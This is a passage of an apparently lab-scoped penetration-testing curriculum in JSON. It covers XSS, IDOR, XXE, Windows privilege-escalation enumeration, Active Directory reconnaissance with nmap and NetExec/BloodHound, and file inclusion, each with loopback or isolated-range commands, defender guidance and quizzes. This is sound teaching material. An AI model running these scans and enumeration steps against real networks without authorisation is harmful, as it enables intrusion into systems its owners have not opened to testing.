      ],
      "sections": [
        {
          "id": "xss-types",
          "title": "XSS types and output contexts",
          "theory": "Cross-site scripting occurs when untrusted data is interpreted as executable browser content. Reflected XSS returns input in the immediate response; stored XSS saves it and later renders it; DOM XSS arises from unsafe client-side DOM operations.",
          "deepDive": "The required defence depends on context: HTML text, attribute, JavaScript, CSS and URL contexts need different encoders. Framework auto-escaping helps when used correctly. Content Security Policy is defence-in-depth, not a replacement for safe output handling. The CyberQuest `/lab/reflect` route puts input into an iframe sandbox that disables script execution, forms, navigation and network access; it demonstrates unsafe HTML context without turning the lesson into a credential theft exercise.",
          "workflow": "Start the local web lab. Open `/lab/reflect` with a harmless HTML marker, inspect the iframe's sandbox attribute and compare `/fixed/reflect` where the input is encoded as text.",
          "commands": [
            {
              "command": "curl -iG --data-urlencode 'name=<h2>CQ-XSS-MARKER</h2>' http://127.0.0.1:8088/lab/reflect",
              "environment": "Kali host → loopback web lab",
              "purpose": "Submit a harmless HTML marker to the reflected-output endpoint.",
              "options": [
                "-i includes response headers",
                "-G creates a query string",
                "--data-urlencode encodes HTML characters",
                "name is the reflection parameter"
              ],
              "expected": "HTTP 200 and an iframe whose srcdoc contains the marker; the outer response escapes iframe attribute characters.",
              "boundary": "Only the loopback training app. Do not test unapproved sites or insert real user data."
            },
            {
              "command": "curl -iG --data-urlencode 'name=<h2>CQ-XSS-MARKER</h2>' http://127.0.0.1:8088/fixed/reflect",
              "environment": "Kali host → loopback web lab",
              "purpose": "Compare the safe text-encoding route.",
              "options": [
                "-i includes status/headers",
                "-G uses query parameters",
                "--data-urlencode encodes the marker",
                "/fixed/reflect renders escaped text"
              ],
              "expected": "The marker is displayed as encoded text inside a preformatted block, not interpreted as HTML.",
              "boundary": "Local training app only."
            }
          ],
          "practice": "Record the reflected parameter, response location, frame sandbox flags, CSP and the difference between vulnerable context and fixed output encoding.",
          "defender": "Correlate suspicious input/output patterns, add CSP, use framework auto-escaping and test stored content before rendering it to another account.",
          "quiz": {
            "question": "Which defence is the primary control for reflected HTML injection?",
            "choices": [
              "Hide the URL",
              "Context-aware output encoding and safe templating",
              "Only blacklist the word script",
              "Disable HTTPS"
            ],
            "correct": 1,
            "explanation": "Correct context-sensitive encoding prevents untrusted data becoming executable markup."
          },
          "workedExample": "The marker may appear as a heading inside the sandboxed iframe. Scripts still cannot run because the sandbox and CSP are restrictive; this is intentional.",
          "troubleshooting": "If the marker does not appear, verify URL encoding and ensure `/lab/reflect` is running. Inspect browser developer tools for the iframe sandbox and CSP.",
          "cleanup": "Clear the browser tab and restart the app if needed; the exercise does not store the reflected marker."
        },
        {
          "id": "xss-dom-defence",
          "title": "DOM XSS, CSP and safe client-side sinks",
          "theory": "DOM XSS occurs when browser-side JavaScript reads attacker-controlled input and writes it into an executable sink such as `innerHTML`. Safer APIs such as `textContent` treat the value as text. Client-side source-to-sink review complements server response testing.",
          "deepDive": "Review `location`, query strings, fragment identifiers, `postMessage`, `innerHTML`, `outerHTML`, `document.write`, `eval` and dynamic script construction. The safe lab uses a sandbox so learners can inspect the DOM effect and policy without accessing parent cookies, origin storage or network targets.",
          "workflow": "Use the browser developer tools on the local training page. Inspect the reflected iframe and compare the `innerHTML` risk model to a `textContent` rendering.",
          "commands": [
            {
              "command": "grep -nE 'innerHTML|outerHTML|document\\.write|eval\\(|textContent' labs/web-security-lab/app.py",
              "environment": "Kali repository directory · normal user",
              "purpose": "Search the local lab source for DOM/rendering sinks and safer text APIs.",
              "options": [
                "grep searches text",
                "-n prints line numbers",
                "-E enables extended regular expressions",
                "the pattern lists common DOM sinks and textContent"
              ],
              "expected": "Matching source lines and line numbers; no output means none of the listed names were found in this server file.",
              "boundary": "Read-only source inspection. Do not execute downloaded JavaScript samples."
            }
          ],
          "practice": "Write a DOM data-flow note: source, transformation, sink, context, sandbox/CSP and remediation. Identify where textContent or framework escaping should be used.",
          "defender": "Deploy CSP report-only before enforcement, monitor violations and include XSS regression tests for each rendering context.",
          "quiz": {
            "question": "Which DOM API treats supplied content as plain text?",
            "choices": [
              "innerHTML",
              "textContent",
              "document.write",
              "eval"
            ],
            "correct": 1,
            "explanation": "textContent inserts text rather than parsing the value as HTML."
          },
          "workedExample": "A safe renderer can display the literal string `<img>` without creating an image element.",
          "troubleshooting": "Use browser DevTools to inspect the live DOM and console; do not loosen the iframe sandbox to enable script execution.",
          "cleanup": "Keep CSP and sandbox protections intact. Clear the browser session after inspection."
        }
      ],
      "assessment": {
        "question": "What proves a web vulnerability?",
        "choices": [
          "A product version guess",
          "A reproducible request/response showing security impact in the assigned local app",
          "A scanner severity label alone",
          "An error message without context"
        ],
        "correct": 1,
        "explanation": "A finding needs a reproducible, scoped observation and a validated impact."
      },
      "deliverable": "XSS assessment report distinguishing reflection, storage and DOM sinks, with encoding/CSP remediation."
    },
    {
      "id": "web-attacks",
      "path": "pentest",
      "title": "Web Attacks: HTTP Verb Tampering, IDOR/BOLA and XXE",
      "level": "Intermediate",
      "duration": "5–7 h",
      "summary": "Test HTTP method handling, object-level authorization and XML parser boundaries using synthetic records and safe local request samples.",
      "prerequisites": [
        "web-auth-access",
        "web-requests-apis"
      ],
      "tools": [
        "Burp Suite",
        "curl",
        "OWASP ZAP",
        "XML parser tooling"
      ],
      "sections": [
        {
          "id": "http-methods",
          "title": "HTTP methods and authorization",
          "theory": "GET, POST, PUT, PATCH, DELETE and OPTIONS have different semantics, but authorization must be enforced for every sensitive action. A hidden button or blocked browser route is not a server-side security control.",
          "deepDive": "Method tampering checks whether an application applies access controls to only one HTTP verb. Object-level authorization failures occur when a user changes a record identifier and the server does not validate ownership. API BOLA/IDOR is one of the most common authorization design failures.",
          "workflow": "Use the local web lab's vulnerable profile route and the fixed authenticated route. Compare anonymous, student and administrator sessions, and vary only the record ID.",
          "commands": [
            {
              "command": "curl -i http://127.0.0.1:8088/lab/profile?id=2",
              "environment": "Kali host → loopback web lab",
              "purpose": "Request synthetic profile 2 through the intentionally vulnerable endpoint.",
              "options": [
                "curl sends an HTTP GET",
                "-i includes status and headers",
                "id=2 selects the fictional profile record"
              ],
              "expected": "HTTP 200 with synthetic record 2, despite no ownership check.",
              "boundary": "Local app only; records are fictional and kept in memory."
            },
            {
              "command": "curl -i http://127.0.0.1:8088/fixed/profile?id=2",
              "environment": "Kali host → loopback web lab",
              "purpose": "Request the same record from the fixed route without authentication.",
              "options": [
                "curl sends a GET request",
                "-i prints status and headers",
                "/fixed/profile performs session and owner checks"
              ],
              "expected": "HTTP 401 because no valid training session cookie is present.",
              "boundary": "Do not modify the lab to accept client-supplied identity headers."
            }
          ],
          "practice": "Record the object owner, authenticated actor, requested object ID, HTTP method, status, returned content and authorization decision.",
          "defender": "Log denied object access and method mismatches, test server-side authorization on every resource operation and use default-deny policies.",
          "quiz": {
            "question": "What is required to prove IDOR/BOLA?",
            "choices": [
              "Changing a URL number only",
              "Showing an actor can access another synthetic user's object without the required permission",
              "An HTTP 200 to a public page",
              "A hidden menu item"
            ],
            "correct": 1,
            "explanation": "The test must show cross-owner access, not merely an identifier change."
          },
          "workedExample": "The vulnerable route returns the fictional Finance record because it omits an ownership check. The fixed route should deny an anonymous request.",
          "troubleshooting": "If the fixed route returns 401/403, check whether the training login is active. Do not add `actor=admin` to the query string; the fixed handler intentionally ignores it.",
          "cleanup": "Log out and clear the demo session cookie after the test."
        },
        {
          "id": "xxe-xml",
          "title": "XML external entities and parser hardening",
          "theory": "XML External Entity (XXE) occurs when an XML parser resolves attacker-controlled external entities. Depending on parser configuration, this can cause local file reads, server-side request forgery or denial of service.",
          "deepDive": "Defences include disabling DTD/external entity resolution, using hardened parser settings, schema validation, input size limits and avoiding XML where simpler formats suffice. Test with a synthetic local DTD marker, not sensitive operating-system files or cloud metadata.",
          "workflow": "Review the XML parser configuration in a deliberately local parser exercise. The current web app does not expose an XML upload route; use a standalone parser fixture or code-review lab rather than inventing an endpoint.",
          "commands": [
            {
              "command": "python3 -c \"import xml.etree.ElementTree as ET; root=ET.fromstring('<note><to>CQ-LAB</to></note>'); print(root.findtext('to'))\"",
              "environment": "Kali host · normal user · local Python",
              "purpose": "Parse a benign XML document using Python's standard ElementTree parser.",
              "options": [
                "python3 -c executes the supplied short Python statement",
                "xml.etree.ElementTree parses XML",
                "fromstring parses the inline string",
                "findtext retrieves the text of the to element"
              ],
              "expected": "The output is `CQ-LAB`. This benign example does not use external entities.",
              "boundary": "Do not add file-reading or network entity URLs. Use synthetic XML only."
            }
          ],
          "practice": "Describe an XXE threat model, affected parser, entity resolution setting, safe parser configuration and required regression test.",
          "defender": "Monitor unexpected outbound requests originating from application services, XML parser errors and file access from web workers.",
          "quiz": {
            "question": "Which parser setting is the primary XXE mitigation?",
            "choices": [
              "Enable external general and parameter entities",
              "Disable DTD and external entity resolution",
              "Allow arbitrary network resolution",
              "Run the parser as root"
            ],
            "correct": 1,
            "explanation": "Disabling external entity resolution prevents the parser from fetching or expanding attacker-controlled external resources."
          },
          "workedExample": "An XML document parsing correctly is not evidence of XXE. The relevant question is whether external entities are resolved.",
          "troubleshooting": "Use only benign parser fixtures and remove any temporary XML files."
        }
      ],
      "assessment": {
        "question": "What proves a web vulnerability?",
        "choices": [
          "A product version guess",
          "A reproducible request/response showing security impact in the assigned local app",
          "A scanner severity label alone",
          "An error message without context"
        ],
        "correct": 1,
        "explanation": "A finding needs a reproducible, scoped observation and a validated impact."
      },
      "deliverable": "Web attack report covering method enforcement, IDOR/BOLA and XXE parser risks."
    },
    {
      "id": "windows-privilege",
      "path": "pentest",
      "title": "Windows Privilege Escalation Assessment",
      "level": "Advanced",
      "duration": "6–10 h",
      "summary": "Enumerate Windows identity, privileges, services, scheduled tasks, registry, ACLs and patch posture; validate safe misconfigurations and remediation on a disposable Windows VM.",
      "prerequisites": [
        "windows-ad-foundations",
        "assessment-setup"
      ],
      "tools": [
        "PowerShell",
        "whoami",
        "sc.exe",
        "icacls",
        "AccessChk",
        "WinPEAS",
        "Seatbelt"
      ],
      "sections": [
        {
          "id": "windows-enumeration",
          "title": "Local identity and privilege enumeration",
          "theory": "After an authorised low-privilege login, determine the Windows version, current identity, groups, token privileges, services, scheduled tasks, writable directories and installed security controls. Enumeration comes before escalation: never assume a scanner's finding is exploitable.",
          "deepDive": "Important local privilege escalation classes include weak service binary/registry ACLs, unquoted service paths, writable scheduled-task targets, excessive token privileges, DLL search-order issues, insecure installer policies and vulnerable drivers. Verify the service account, start type, executable path, ACL inheritance and trigger conditions before claiming impact.",
          "workflow": "Sign in to the CyberQuest disposable Windows client as the seeded non-admin user. Run read-only discovery and save the outputs under the lab evidence folder.",
          "commands": [
            {
              "command": "whoami /all",
              "environment": "Windows disposable VM · synthetic low-privilege user · PowerShell or CMD",
              "purpose": "Display the current security token, groups and privileges.",
              "options": [
                "whoami displays the current identity",
                "/all includes group SIDs, privileges and logon information"
              ],
              "expected": "A user identity, group membership list and privilege list; content depends on the seeded account.",
              "boundary": "Run only inside the disposable Windows guest. Redact domain/user details before sharing."
            },
            {
              "command": "Get-CimInstance Win32_Service | Select-Object Name,StartName,State,PathName",
              "environment": "Windows disposable VM · PowerShell",
              "purpose": "List service names, run-as accounts, state and executable paths.",
              "options": [
                "Get-CimInstance queries CIM/WMI",
                "Win32_Service selects service objects",
                "Select-Object chooses the four fields shown"
              ],
              "expected": "PowerShell rows showing services and their accounts/paths; output can be large.",
              "boundary": "Read-only enumeration. Do not change service configuration on your everyday Windows host."
            }
          ],
          "practice": "Identify a service or scheduled task configured unsafely in the lab. Record its run-as identity, binary path, ACL, trigger and low-privilege write capability before making any changes.",
          "defender": "Monitor service installations, binary replacement, scheduled-task changes, privileged process launches and token elevation. Apply least privilege and protected service paths.",
          "quiz": {
            "question": "Why does a writable service executable path matter?",
            "choices": [
              "It changes the lock screen",
              "A low-privilege user may influence code executed by a more privileged service",
              "It disables Defender automatically",
              "It reveals the Wi-Fi password"
            ],
            "correct": 1,
            "explanation": "The risk depends on write permissions, service identity and execution/trigger conditions."
          },
          "workedExample": "An executable running as LocalSystem is not vulnerable by itself. The relevant evidence is that a lower-privileged principal can modify the executable or its parent path.",
          "troubleshooting": "Access denied is expected for some service metadata. Use the documented read-only analyst account or approved local group; do not grant yourself admin rights.",
          "cleanup": "Do not replace service binaries in the host OS. Revert the Windows VM snapshot after any controlled validation."
        },
        {
          "id": "windows-acl-remediation",
          "title": "Service, task and registry permissions: validate and fix",
          "theory": "Windows ACLs apply to files, registry keys and service objects. A service's ImagePath, service DACL, binary ACL and parent-directory ACL may all affect whether a low-privilege account can influence privileged execution.",
          "deepDive": "Commands such as `icacls`, `Get-Acl`, `sc.exe qc` and `Get-ScheduledTask` expose different parts of the configuration. AccessChk and WinPEAS can accelerate enumeration but should be reviewed for false positives. Remediation requires removing unintended write rights and then verifying the service still functions.",
          "workflow": "Choose one finding in the disposable VM. Capture the service configuration and ACL evidence, apply the least change needed, then repeat the read-only checks.",
          "commands": [
            {
              "command": "sc.exe qc <LAB_SERVICE_NAME>",
              "environment": "Windows disposable VM · normal user",
              "purpose": "Read the configuration of the named lab service.",
              "options": [
                "sc.exe is the Service Controller utility",
                "qc queries service configuration",
                "LAB_SERVICE_NAME is the exact service name returned by enumeration"
              ],
              "expected": "SERVICE_NAME, TYPE, START_TYPE, BINARY_PATH_NAME, service account and dependencies when available.",
              "boundary": "Only query the specifically named lab service."
            },
            {
              "command": "icacls \"C:\\\\CyberQuestLab\\\\bin\\\\training-service.exe\"",
              "environment": "Windows disposable VM · normal user",
              "purpose": "Display file and inherited ACL permissions on the training service binary.",
              "options": [
                "icacls displays/changes Windows ACLs",
                "the quoted path identifies the lab executable",
                "no permission-changing option is supplied"
              ],
              "expected": "An ACL listing of principals and rights; inspect whether the training user has write/modify.",
              "boundary": "Read-only. Do not run `icacls /grant` or alter system service permissions outside the exercise."
            }
          ],
          "practice": "Submit before/after ACL output, service configuration, principal/right mapping, remediation and retest. Explain why the fix preserves intended service availability.",
          "defender": "Use service hardening, protected directories, restricted service DACLs, signed binaries, application control and change monitoring.",
          "quiz": {
            "question": "What is the strongest validation of a permission fix?",
            "choices": [
              "The scanner no longer prints a warning",
              "The intended low-privilege write is denied and the service remains healthy",
              "The service is deleted",
              "The account is made local administrator"
            ],
            "correct": 1,
            "explanation": "A fix must remove the attack condition and preserve normal operations."
          },
          "workedExample": "An ACL that grants only read/execute to the training user reduces the ability to replace the service binary; verify via the same account after the change.",
          "troubleshooting": "If the service no longer starts after a change, revert the snapshot and inspect the full inherited ACL chain before retrying.",
          "cleanup": "Restore the VM baseline if the exercise modifies services or registry state."
        }
      ],
      "assessment": {
        "question": "Which Windows evidence should be collected before a local escalation test?",
        "choices": [
          "Only the OS wallpaper",
          "Current token, service/task configuration, ACLs and trigger conditions",
          "A list of public IP addresses",
          "Only the antivirus version"
        ],
        "correct": 1,
        "explanation": "Privilege escalation should be based on a reproducible configuration weakness."
      },
      "deliverable": "Windows local privilege-escalation assessment and verified remediation report."
    },
    {
      "id": "enterprise-networks",
      "path": "pentest",
      "title": "Attacking Enterprise Networks",
      "level": "Advanced",
      "duration": "6–10 h",
      "summary": "Assess a multi-segment enterprise range from scoped discovery through services, identity, internal routes, segmentation, attack paths and retesting.",
      "prerequisites": [
        "networking-foundations",
        "service-enumeration",
        "pivoting-tunneling",
        "active-directory-testing"
      ],
      "tools": [
        "Nmap",
        "NetExec",
        "Impacket",
        "BloodHound",
        "Wireshark",
        "tcpdump",
        "SSH"
      ],
      "sections": [
        {
          "id": "enterprise-scope-map",
          "title": "Scope, network discovery and service inventory",
          "theory": "Enterprise assessments involve subnets, VLANs, directory services, shared file stores, management endpoints and user devices. Build a scope map before scanning. Discovery and service enumeration should be rate controlled and tied to named assets and business roles.",
          "deepDive": "Host discovery may miss systems that suppress probes. Service banners can be stale or misleading. Use Nmap for narrow discovery, then validate services with protocol-specific tools such as SMB/RPC/LDAP/Kerberos clients. Associate each result with an owner, time and evidence reference.",
          "workflow": "Use the CyberQuest Windows AD network. Confirm the host-only route to 10.77.0.0/24 and discover only that isolated range.",
          "commands": [
            {
              "command": "ip route get 10.77.0.10 && nmap -sn 10.77.0.0/24",
              "environment": "Kali native terminal · Windows AD lab active",
              "purpose": "Confirm the private route and discover responsive hosts on the AD lab subnet.",
              "options": [
                "ip route get shows how the host routes to the domain controller",
                "&& runs discovery only if the route command succeeds",
                "nmap -sn performs host discovery without a port scan",
                "10.77.0.0/24 is the named CyberQuest host-only range"
              ],
              "expected": "A route using the CyberQuest libvirt host-only interface and any responsive lab hosts; DC should use 10.77.0.10 when running.",
              "boundary": "Only use the private AD range when the lab README confirms the isolated network is active. Never replace it with a home/work/school CIDR."
            },
            {
              "command": "nmap -sV -p 53,88,135,139,389,445,464,636,3268 10.77.0.10",
              "environment": "Kali native terminal · normal user · isolated AD lab",
              "purpose": "Identify common directory-controller services on the single lab DC.",
              "options": [
                "-sV probes service/version information",
                "-p lists only DNS, Kerberos, RPC, NetBIOS, LDAP, SMB and Global Catalog ports",
                "10.77.0.10 is the named lab domain controller"
              ],
              "expected": "Nmap reports open/closed/filtered service ports and possible version details; the exact set depends on VM state.",
              "boundary": "Single in-scope lab DC only. Do not broaden to an external network."
            }
          ],
          "practice": "Create a network diagram showing subnets, roles, reachable services, trust boundaries and exclusions. Separate confirmed hosts from silent/unknown assets.",
          "defender": "Use segmentation, asset inventory, monitored admin paths, service allow-lists and detections for east-west scanning and lateral movement.",
          "quiz": {
            "question": "Why does host discovery on a subnet not prove all assets are visible?",
            "choices": [
              "Nmap always sees every host",
              "Firewalls and host settings may suppress discovery probes",
              "The subnet is encrypted",
              "Every host must have port 80 open"
            ],
            "correct": 1,
            "explanation": "Discovery visibility depends on probe response and network policy."
          },
          "workedExample": "A host not responding to ping/ARP discovery may still be present; corroborate with inventory, DHCP, DNS and controller logs.",
          "troubleshooting": "No route: confirm `cyberquest-ad-isolated` is active and host route exists. No DC response: start the VM and check its static address before scanning.",
          "cleanup": "Stop scans and restore the VM snapshots after any active validation."
        },
        {
          "id": "enterprise-identity-paths",
          "title": "SMB, LDAP, Kerberos and attack-path validation",
          "theory": "Enterprise identity tests combine SMB shares, LDAP objects, Kerberos configuration, NTLM policy, WinRM/remote management and directory ACLs. BloodHound models relationships and permissions; it does not prove every path is exploitable without validating the underlying rights and conditions.",
          "deepDive": "Use synthetic domain users seeded by the CyberQuest AD setup. Enumerate shares and directory permissions with low-privilege credentials; identify weak service accounts, excessive group memberships, delegation issues and misconfigured ACLs. Do not dump live user data or reuse personal accounts.",
          "workflow": "Run authenticated SMB enumeration against the lab DC using the seeded user. Then collect directory relationships using the lab's documented BloodHound/SharpHound workflow and verify one path with a read-only test.",
          "commands": [
            {
              "command": "nxc smb 10.77.0.10 -u <SYNTHETIC_LAB_USER> -p '<LAB_ONLY_PASSWORD>' --shares",
              "environment": "Kali native terminal · normal user · isolated AD VM",
              "purpose": "List SMB shares using the seeded low-privilege domain account.",
              "options": [
                "nxc smb selects NetExec's SMB module",
                "10.77.0.10 is the domain controller",
                "-u supplies the synthetic lab username",
                "-p supplies its temporary password",
                "--shares requests share enumeration"
              ],
              "expected": "Authenticated/failed status and permitted share names/permissions; output varies by lab seed.",
              "boundary": "Only use the synthetic `cyberquest.test` account and private DC. Command-line password may enter shell history; use a temporary lab value."
            },
            {
              "command": "nxc ldap 10.77.0.10 -u <SYNTHETIC_LAB_USER> -p '<LAB_ONLY_PASSWORD>' -M bloodhound",
              "environment": "Kali native terminal · normal user · isolated AD VM",
              "purpose": "Run the available NetExec BloodHound collection module where installed.",
              "options": [
                "nxc ldap selects the LDAP module",
                "the IP is the lab domain controller",
                "-u/-p are synthetic lab credentials",
                "-M selects the module name"
              ],
              "expected": "Collection status and output file references if the module is installed and LDAP authentication succeeds; exact syntax may vary by NetExec release.",
              "boundary": "Only use synthetic domain credentials on the isolated range. Inspect module help first; do not collect personal or production AD data."
            }
          ],
          "practice": "Map one relationship or misconfiguration, cite the data source, test the permission boundary with a synthetic account and report whether the potential path was confirmed.",
          "defender": "Correlate SMB share access, LDAP queries, Kerberos activity, remote admin and suspicious directory group/ACL changes. Reduce excessive rights and rotate weak service secrets.",
          "quiz": {
            "question": "What does a BloodHound path represent?",
            "choices": [
              "A guaranteed exploit",
              "A sequence of directory relationships/permissions that needs validation",
              "A network cable map",
              "A firewall rule"
            ],
            "correct": 1,
            "explanation": "Attack-path analytics reveal possible relationships; validate the rights and preconditions."
          },
          "workedExample": "An account being a member of a group is evidence of a relationship; actual impact depends on the group's permissions and target ACL.",
          "troubleshooting": "If NetExec module syntax differs, inspect `nxc ldap -h` and installed modules. Do not use broad collection outside the isolated AD range.",
          "cleanup": "Exit remote sessions, remove collection files and revert the disposable AD snapshots as described in the range guide."
        }
      ],
      "assessment": {
        "question": "What makes an enterprise attack-path finding valid?",
        "choices": [
          "A tool displays a red path",
          "A scoped relationship is validated against actual permissions and target impact",
          "A user is visible in LDAP",
          "A port is open"
        ],
        "correct": 1,
        "explanation": "A path is a hypothesis until the permissions and impact are confirmed."
      },
      "deliverable": "Enterprise network assessment report with discovery map, SMB/LDAP evidence, attack-path validation and remediation."
    },
    {
      "id": "common-applications",
      "path": "pentest",
      "title": "Attacking Common Applications and Middleware",
      "level": "Advanced",
      "duration": "6–10 h",
      "summary": "Inventory common web/enterprise applications and validate exposed admin routes, outdated components, default configuration and plugin risks in a controlled local range.",
      "prerequisites": [
        "service-enumeration",
        "web-recon-ffuf",
        "assessment-setup"
      ],
      "tools": [
        "WhatWeb",
        "Nikto",
        "Nmap",
        "ffuf",
        "curl",
        "WPScan"
      ],
      "sections": [
        {
          "id": "app-fingerprinting",
          "title": "Application fingerprinting and exposed management surfaces",
          "theory": "Common enterprise applications include CMS platforms, CI servers, repositories, admin consoles, Java application servers, reverse proxies and database management tools. Identifying a technology is an initial observation; it is not proof of a vulnerability.",
          "deepDive": "Use response headers, HTML assets, paths, service banners, package metadata and documented admin endpoints. Record confidence and version uncertainty. A scanner can misidentify proxies, custom banners or backported packages. Review authentication boundaries, plugin/update policy, default services and management-plane exposure.",
          "workflow": "Fingerprint the CyberQuest local Web Security Lab and compare headers, HTML and scanner observations; do not assume it runs WordPress/Jenkins if it does not.",
          "commands": [
            {
              "command": "whatweb http://127.0.0.1:8088/",
              "environment": "Kali native terminal · normal user → loopback web lab",
              "purpose": "Identify web technologies exposed by the local training app.",
              "options": [
                "whatweb fingerprints HTTP technologies",
                "the URL points to the loopback training service"
              ],
              "expected": "A short report with server/framework/content indicators if exposed; results depend on the installed signature database.",
              "boundary": "Only point the scanner at 127.0.0.1 or the explicitly assigned private lab service."
            },
            {
              "command": "nikto -host http://127.0.0.1:8088 -maxtime 30s",
              "environment": "Kali native terminal · normal user → loopback web lab",
              "purpose": "Run a time-bounded web configuration check against the local service.",
              "options": [
                "-host selects the target URL",
                "-maxtime limits scan duration to 30 seconds",
                "Nikto checks common web server paths and configuration indicators"
              ],
              "expected": "Findings vary by version and target; scanner warnings require manual validation.",
              "boundary": "Loopback only. Do not run against unrelated websites or increase scope automatically."
            }
          ],
          "practice": "Create an inventory with application, observed indicator, likely version, confidence, exposed admin surface, authentication boundary and remediation owner.",
          "defender": "Restrict management interfaces, patch supported versions, remove unused components, enforce MFA and monitor administrative route access.",
          "quiz": {
            "question": "What is the correct use of an application fingerprint?",
            "choices": [
              "Claim a CVE immediately",
              "Form a hypothesis, then validate version/configuration and exploit prerequisites",
              "Assume every plugin is vulnerable",
              "Run every exploit module"
            ],
            "correct": 1,
            "explanation": "Fingerprinting is an initial lead and needs corroborating evidence."
          },
          "workedExample": "A `Server` header can be changed or hidden; compare multiple independent indicators and the installed package source if possible.",
          "troubleshooting": "If WhatWeb/Nikto is missing, inspect package availability with apt-cache. If the target is offline, start the local web app using its README.",
          "cleanup": "Stop scanners and preserve only the output necessary for the local report."
        },
        {
          "id": "middleware-config-review",
          "title": "Middleware configuration, exposed consoles and trust boundaries",
          "theory": "Web applications depend on surrounding components: reverse proxies, web servers, application runtimes, message brokers, CI services, caches and administrative consoles. A weakness may exist in the application itself, a plugin, an exposed management interface, an unsafe default, or the way two components trust each other. A service banner or product fingerprint is only a lead; it does not prove that a component is vulnerable.",
          "deepDive": "Separate the data plane from the management plane. Public application routes process user requests; management interfaces change configuration, deploy code or reveal operational state and should normally be reachable only by authorised administrators through a protected management network. Reverse proxies can hide backend versions or rewrite headers, and vendors sometimes backport security fixes without changing the upstream version string. Validate the actual package/build, configuration and affected feature before assigning a CVE. Review default accounts, debug endpoints, directory listings, backup files, health/metrics routes, plugin inventory, update channels, TLS termination and upstream trust. Record the evidence source, confidence and limitations for each observation.",
          "workflow": "Start the local CyberQuest Web Security Lab. Inspect the loopback service's HTTP response and selected metadata. Compare the observations with the application README and its actual configuration. Build a table of component, evidence, confidence, exposure, authentication control and recommended action. Do not invent WordPress, Jenkins, Tomcat or other products when the local target does not run them.",
          "commands": [
            {
              "command": "nmap -sV -p 8088 --script http-title,http-server-header 127.0.0.1",
              "environment": "Kali native terminal · normal user → loopback CyberQuest web lab",
              "purpose": "Identify the local TCP service and request its HTTP title and server-header metadata.",
              "options": [
                "-sV asks Nmap to probe open ports to identify service/version information",
                "-p 8088 limits the scan to TCP port 8088",
                "--script http-title,http-server-header runs only these two HTTP metadata scripts",
                "127.0.0.1 is the loopback address for this same computer"
              ],
              "expected": "When the local lab is running, expect port 8088 to be reported as an HTTP service and one or both scripts may show response metadata. If it is stopped, the port may be closed. Output depends on the actual local application and Nmap version.",
              "boundary": "Only scan 127.0.0.1 for this exercise. Do not replace the address with a public or third-party target. A service fingerprint is not proof of a vulnerability."
            },
            {
              "command": "curl -sS -D - -o /dev/null http://127.0.0.1:8088/",
              "environment": "Kali native terminal · normal user → loopback CyberQuest web lab",
              "purpose": "Display the HTTP response headers while discarding the response body.",
              "options": [
                "-s enables silent progress output",
                "-S still displays errors when silent mode is enabled",
                "-D - writes response headers to standard output; the hyphen means the terminal",
                "-o /dev/null discards the response body on Linux",
                "The URL points to the local web lab on port 8088"
              ],
              "expected": "A running service returns an HTTP status line and headers such as Content-Type, Cache-Control or security headers. Exact headers depend on the lab version. A connection error means the service is not listening at that address/port.",
              "boundary": "This request is restricted to the local CyberQuest service. Do not use this command to test unrelated services without an approved scope."
            }
          ],
          "practice": "Create a component-review table for the local lab. Include each confirmed component, evidence source, exposed interface, authentication requirement, update status, confidence level and defensive recommendation. Mark unknown values as unknown instead of guessing. Identify at least one management-plane control and explain why it should not be exposed to ordinary application users.",
          "defender": "Keep management interfaces on a separate restricted network, remove unused services and default accounts, patch supported components, require strong authentication and MFA, validate upstream TLS, disable debug routes in production, log administrative access and monitor unexpected changes to application configuration.",
          "quiz": {
            "question": "A scanner reports a web-server product and version from a response header. What should the assessor do next?",
            "choices": [
              "Report every CVE associated with that version immediately",
              "Corroborate the product/build and configuration, then verify whether the vulnerable feature is present",
              "Assume the backend has the same version as the proxy header",
              "Run an exploit against every matching product"
            ],
            "correct": 1,
            "explanation": "Headers and fingerprints can be hidden, rewritten or inaccurate. A defensible finding requires corroboration and verification of the affected component and vulnerable condition."
          },
          "workedExample": "Suppose a response header says Server: ExampleProxy/4.2. Record that exact observation and the request that produced it. Then compare the proxy configuration and package metadata. If the host package shows a vendor build with backported fixes, do not claim that the upstream version number alone proves exposure. Your conclusion should state the evidence and remaining uncertainty.",
          "troubleshooting": "If Nmap reports the port closed, start the local Web Security Lab using its README and repeat the loopback check. If the HTTP scripts return no title or server header, inspect the raw response with curl and record that the header is absent; do not treat absence as a failed scan. If a scanner is missing, inspect its package availability and version before installing anything.",
          "cleanup": "Stop the local web lab when the exercise is complete. Save only the loopback scan output and header observations needed for the training report."
        }
      ],
      "assessment": {
        "question": "Which evidence supports a defensible common-application finding?",
        "choices": [
          "A guessed product name",
          "A verified configuration or vulnerable component with reproducible impact",
          "A scanner's title alone",
          "A screenshot of the login screen"
        ],
        "correct": 1,
        "explanation": "Evidence should identify the actual affected component and show security impact."
      },
      "deliverable": "Application inventory and configuration assessment report with remediation and retest."
    },
    {
      "id": "file-inclusion",
      "path": "pentest",
      "title": "File Inclusion and Path Traversal: LFI and RFI",
      "level": "Intermediate",
      "duration": "5–7 h",
      "summary": "Study path traversal, local/remote file inclusion, canonicalisation and allow-listed retrieval using a synthetic fixture-only local web target.",
      "prerequisites": [
        "web-requests-apis",
        "assessment-setup"
      ],
      "tools": [
        "curl",
        "Burp Suite",
        "OWASP ZAP",
        "Python",
        "OWASP WSTG"
      ],
      "sections": [
        {
          "id": "path-traversal-model",
          "title": "Path traversal, local file inclusion and remote file inclusion",
          "theory": "Path traversal occurs when an application constructs a filesystem path from untrusted input and fails to enforce the intended directory. Local file inclusion (LFI) loads a local file based on user input; remote file inclusion (RFI) causes the application to load a remote resource. The impact depends on the file source, parser and execution context.",
          "deepDive": "Common inputs include `../`, encoded separators, absolute paths, symlink paths and alternate encodings. The CyberQuest lab route intentionally permits traversal from `fixtures/public` into a second synthetic fixture directory but confines canonical paths to `fixtures/`; it cannot read `/etc/passwd`, SSH keys or arbitrary host files. The fixed route uses an allow-list.",
          "workflow": "Start the local Web Security Lab and compare the vulnerable route and allow-listed fixed route using the synthetic internal marker.",
          "commands": [
            {
              "command": "curl -iG --data-urlencode 'name=notice.txt' http://127.0.0.1:8088/lab/file",
              "environment": "Kali host → loopback web lab",
              "purpose": "Read the public synthetic fixture from the vulnerable route.",
              "options": [
                "curl sends an HTTP request",
                "-i includes status and response headers",
                "-G puts data in the query string",
                "--data-urlencode encodes the file name"
              ],
              "expected": "HTTP 200 and the public fixture text.",
              "boundary": "Use only the loopback CyberQuest lab."
            },
            {
